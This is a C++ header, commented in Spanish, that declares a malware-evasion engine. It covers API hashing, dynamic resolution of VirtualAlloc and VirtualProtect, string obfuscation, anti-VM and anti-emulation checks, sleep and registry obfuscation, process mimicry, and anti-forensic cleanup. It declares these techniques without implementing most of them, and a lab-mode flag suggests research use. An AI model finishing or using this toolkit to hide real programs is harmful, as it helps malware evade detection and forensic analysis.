#pragma once

#include <windows.h>
#include <string>
#include <vector>
#include <memory>

// ==================== TÉCNICAS AVANZADAS DE EVASIÓN ====================

// Hash djb2 (h*33+c) evaluado en tiempo de compilación. Al usar esta misma
// función para generar las constantes y para comparar, ya no pueden
// desincronizarse (antes las constantes venían de otro algoritmo).
namespace apihash {
    constexpr DWORD Hash(const char* s, DWORD h = 0) {
        return (*s == '\0')
            ? h
            : Hash(s + 1, static_cast<DWORD>(((h << 5) + h) + static_cast<unsigned char>(*s)));
    }
}

class EvasionEngine {
private:
    // API Hashing para resolución dinámica (nombre base, en mayúsculas)
    static constexpr DWORD KERNEL32_HASH = apihash::Hash("KERNEL32.DLL");
    static constexpr DWORD NTDLL_HASH = apihash::Hash("NTDLL.DLL");
    static constexpr DWORD ADVAPI32_HASH = apihash::Hash("ADVAPI32.DLL");

    // Hashes de funciones críticas (no se usan aún: quedan documentados)
    static constexpr DWORD LOADLIBRARYA_HASH = apihash::Hash("LoadLibraryA");
    static constexpr DWORD GETPROCADDRESS_HASH = apihash::Hash("GetProcAddress");
    static constexpr DWORD VIRTUALALLOC_HASH = apihash::Hash("VirtualAlloc");
    static constexpr DWORD VIRTUALPROTECT_HASH = apihash::Hash("VirtualProtect");

    // Punteros a funciones resueltas dinámicamente
    typedef HMODULE (WINAPI* fnLoadLibraryA)(LPCSTR);
    typedef FARPROC (WINAPI* fnGetProcAddress)(HMODULE, LPCSTR);
    typedef LPVOID (WINAPI* fnVirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);
    typedef BOOL (WINAPI* fnVirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);

    fnLoadLibraryA pLoadLibraryA;
    fnGetProcAddress pGetProcAddress;
    fnVirtualAlloc pVirtualAlloc;
    fnVirtualProtect pVirtualProtect;

    // Estado de inicialización
    bool initialized;
    bool labMode;   // modo laboratorio: no bloquea la ejecución por anti-VM

public:
    EvasionEngine();
    ~EvasionEngine();

    // Inicialización
    bool Initialize();
    void SetLabMode(bool enabled) { labMode = enabled; }

    // String Obfuscation
    static std::string DecryptString(const std::string& encrypted);
    static std::string EncryptString(const std::string& plain);

    // API Resolution
    FARPROC GetAPIAddress(HMODULE hModule, const char* functionName);
    HMODULE LoadModuleDynamic(const char* moduleName);

    // Anti-Emulation Avanzado
    bool IsEmulatedEnvironment();
    bool CheckTimingAnomalies();
    bool CheckMemoryArtifacts();
    bool CheckHypervisorPresence();

    // Sleep Obfuscation
    void ObfuscatedSleep(DWORD milliseconds);

    // Registry Obfuscation
    bool CreateObfuscatedRegistryKey(HKEY hKey, const char* subKey, const char* valueName, const char* valueData);

    // Behavioral Obfuscation
    void RandomizeBehavior();
    void MimicLegitimateProcess();

    // Anti-Forensic
    void ClearMemoryArtifacts();

    // Network Evasion (si se implementa)
    bool CheckNetworkIsolation();

    // Singleton access
    static EvasionEngine& GetInstance() {
        static EvasionEngine instance;
        return instance;
    }

private:
    // Funciones auxiliares
    DWORD HashString(const char* string);
    HMODULE GetModuleHandleByHash(DWORD hash);
    bool ResolveCriticalAPIs();

    // Técnicas de anti-emulación específicas
    bool CheckCPUID();
    bool CheckRDTSC();
    bool CheckVMArtifacts();
};

// ==================== MACROS DE OFUSCACIÓN ====================

// Macro para ofuscar strings en tiempo de compilación
#define OBFUSCATE_STR(str) EvasionEngine::DecryptString(EvasionEngine::EncryptString(str))

// Macro para llamadas API ofuscadas
#define OBFUSCATED_CALL(func, ...) \
    reinterpret_cast<decltype(&func)>( \
        EvasionEngine::GetInstance().GetAPIAddress( \
            GetModuleHandleA(OBFUSCATE_STR("kernel32.dll")), \
            OBFUSCATE_STR(#func) \
        ) \
    )(__VA_ARGS__)

// Nota: EvasionEngine es un singleton - usar GetInstance() para acceder